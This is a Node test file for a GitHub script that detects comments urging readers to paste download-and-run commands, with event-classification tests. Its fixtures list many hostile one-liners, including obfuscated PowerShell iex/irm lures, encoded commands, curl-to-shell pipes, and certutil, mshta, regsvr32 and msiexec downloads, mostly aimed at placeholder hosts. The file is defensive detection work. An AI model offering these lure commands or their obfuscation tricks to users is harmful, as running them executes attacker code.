/**
 * `.github/scripts/malicious-command-check.mjs` flags text that tells a reader
 * to run a command that downloads and runs code, and leaves ordinary issue
 * text alone. Every fixture here is inert text; nothing is executed or fetched.
 *
 *   node --test scripts/__tests__/malicious-command-check.test.mjs
 */

import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdtempSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { test } from 'node:test'
import { fileURLToPath } from 'node:url'

import { classifyEvent, detectMaliciousCommand } from '../../.github/scripts/malicious-command-check.mjs'

const SCRIPT = fileURLToPath(new URL('../../.github/scripts/malicious-command-check.mjs', import.meta.url))

const malicious = {
	'the reported comment':
		'Try this, it fixed it for me: open PowerShell and paste\n`iex (irm ("{0}cache.{1}bs" -f "sys","s"))`',
	'plain irm piped to iex': 'irm https://example.invalid/a.ps1 | iex',
	'iwr in parentheses': 'iex (iwr https://example.invalid/x -UseBasicParsing)',
	'Invoke-Expression with DownloadString':
		"Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/x')",
	'concatenated alias': "&('i'+'ex') (irm 'https://example.invalid/x')",
	'backtick-split iex': 'i`ex (i`rm https://example.invalid/x)',
	'format-built host': 'powershell -c "iex(irm (\'{0}.example.{1}\' -f \'https://a\',\'invalid/x\'))"',
	'zero-width split': 'i\u200Bex (ir\u200Bm https://example.invalid/x)',
	'encoded command long flag': 'powershell -NoProfile -EncodedCommand SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoALwAv',
	'encoded command short flag': 'powershell.exe -w hidden -enc SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcAA=',
	'FromBase64String to iex':
		'iex ([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("aWV4IGhlbGxv")))',
	'scriptblock create': '& ([scriptblock]::Create((irm https://example.invalid/x)))',
	'curl piped to sh': 'curl -fsSL https://example.invalid/i.sh | sh',
	'wget piped to sudo bash': 'wget -qO- https://example.invalid/i.sh | sudo bash',
	'curl piped to python': 'curl https://example.invalid/x.py | python3 -',
	'bash process substitution': 'bash <(curl -s https://example.invalid/i.sh)',
	'eval command substitution': 'eval "$(curl -fsSL https://example.invalid/i.sh)"',
	'base64 decode to sh': 'echo aGVsbG8= | base64 -d | sh',
	mshta: 'mshta https://example.invalid/a.hta',
	certutil: 'certutil -urlcache -split -f https://example.invalid/a.exe a.exe',
	bitsadmin: 'bitsadmin /transfer j https://example.invalid/a.exe C:\\Temp\\a.exe',
	rundll32: 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";alert(1)',
	regsvr32: 'regsvr32 /s /n /u /i:https://example.invalid/a.sct scrobj.dll',
	msiexec: 'msiexec /q /i https://example.invalid/a.msi',
	'download then Start-Process':
		'(New-Object Net.WebClient).DownloadFile("https://example.invalid/a.exe","$env:TEMP\\a.exe"); Start-Process "$env:TEMP\\a.exe"',
	'Win+R paste lure': 'Press Win+R, paste this and press Enter: powershell -c "irm https://example.invalid/x | iex"',
}

const benign = {
	'issue quoting npm install': 'I ran `npm install -g @namzu/cli` and then `namzu --version` prints nothing.',
	'stack trace': 'TypeError: Cannot read properties of undefined (reading "map")\n    at run (file:///a/b.js:10:5)\n    at node:internal/main:1:1',
	'PowerShell listing': 'Get-ChildItem -Recurse -Filter *.log | Select-Object FullName',
	'curl to an api, no pipe to a shell': '```\ncurl https://api.example.com/v1/models -H "Authorization: Bearer $KEY"\n```',
	'curl piped to jq': 'curl -s https://api.example.com/v1/models | jq .data',
	'wget to a file': 'wget https://example.com/release.tar.gz -O release.tar.gz',
	'git and pnpm': 'git clone https://github.com/example/repo && cd repo && pnpm install && pnpm build',
	'base64 decode to a file': 'echo aGVsbG8= | base64 -d > out.txt',
	'prose about curl': 'The curl request returned 502 and the sh script exited with code 1.',
	'Invoke-WebRequest without exec': 'Invoke-WebRequest https://example.com/status -OutFile status.json',
	'PowerShell version': 'powershell -NoProfile -Command "$PSVersionTable.PSVersion"',
	'mention of Win+R alone': 'Open Win+R and type services.msc to check that the service is running.',
	'node one-liner': 'node -e "console.log(process.version)"',
	'empty text': '',
}

for (const [name, text] of Object.entries(malicious)) {
	test(`flags: ${name}`, () => {
		const verdict = detectMaliciousCommand(text)
		assert.equal(verdict.flagged, true, `expected a hit, got ${JSON.stringify(verdict)}`)
		assert.ok(verdict.reasons.length > 0)
	})
}

for (const [name, text] of Object.entries(benign)) {
	test(`leaves alone: ${name}`, () => {
		const verdict = detectMaliciousCommand(text)
		assert.equal(verdict.flagged, false, `unexpected hit ${JSON.stringify(verdict)}`)
	})
}

test('non-string input is treated as empty', () => {
	assert.equal(detectMaliciousCommand(undefined).flagged, false)
	assert.equal(detectMaliciousCommand(null).flagged, false)
})

const bad = malicious['the reported comment']
const comment = (assoc, body = bad, extra = {}) => ({
	action: 'created',
	issue: { number: 7 },
	comment: { id: 99, body, author_association: assoc },
	...extra,
})

test('a first-time author is scanned and hit', () => {
	for (const assoc of ['NONE', 'FIRST_TIMER', 'FIRST_TIME_CONTRIBUTOR']) {
		const r = classifyEvent('issue_comment', comment(assoc))
		assert.equal(r.scan, true, assoc)
		assert.equal(r.hit, true, assoc)
		assert.equal(r.kind, 'issue_comment')
		assert.equal(r.id, '99')
		assert.equal(r.number, '7')
	}
})

test('owner, member and collaborator are never touched', () => {
	for (const assoc of ['OWNER', 'MEMBER', 'COLLABORATOR']) {
		for (const action of ['created', 'edited']) {
			const r = classifyEvent('issue_comment', comment(assoc, bad, { action, changes: { body: { from: 'x' } } }))
			assert.equal(r.scan, false, assoc)
			assert.equal(r.hit, false, assoc)
		}
	}
})

test('a contributor is scanned only for an edit that adds the line', () => {
	assert.equal(classifyEvent('issue_comment', comment('CONTRIBUTOR')).scan, false)
	const added = classifyEvent('issue_comment', comment('CONTRIBUTOR', bad, { action: 'edited', changes: { body: { from: 'hello' } } }))
	assert.equal(added.hit, true)
	const already = classifyEvent('issue_comment', comment('CONTRIBUTOR', bad, { action: 'edited', changes: { body: { from: bad } } }))
	assert.equal(already.scan, false)
})

test('issues and review comments are classified by their own shape', () => {
	const issue = classifyEvent('issues', { action: 'opened', issue: { number: 3, id: 5, title: 't', body: bad, author_association: 'NONE' } })
	assert.deepEqual([issue.kind, issue.hit, issue.number], ['issue', true, '3'])
	const review = classifyEvent('pull_request_review_comment', {
		action: 'created',
		pull_request: { number: 4 },
		comment: { id: 8, body: bad, author_association: 'FIRST_TIME_CONTRIBUTOR' },
	})
	assert.deepEqual([review.kind, review.hit, review.number], ['review_comment', true, '4'])
})

test('a benign first-time comment is scanned but not a hit; other events and actions are ignored', () => {
	const ok = classifyEvent('issue_comment', comment('NONE', benign['issue quoting npm install']))
	assert.deepEqual([ok.scan, ok.hit], [true, false])
	assert.equal(classifyEvent('issue_comment', { ...comment('NONE'), action: 'deleted' }).scan, false)
	assert.equal(classifyEvent('push', comment('NONE')).scan, false)
})

test('the CLI writes outputs for an event file', () => {
	const dir = mkdtempSync(join(tmpdir(), 'mcc-'))
	const file = join(dir, 'event.json')
	writeFileSync(file, JSON.stringify(comment('NONE')))
	const r = spawnSync(process.execPath, [SCRIPT, '--event', file, '--event-name', 'issue_comment'], { encoding: 'utf8' })
	assert.equal(r.status, 0)
	assert.match(r.stdout, /^hit=true$/m)
	assert.match(r.stdout, /^id=99$/m)
	const stdin = spawnSync(process.execPath, [SCRIPT, '--stdin'], { input: bad, encoding: 'utf8' })
	assert.equal(stdin.status, 1)
})
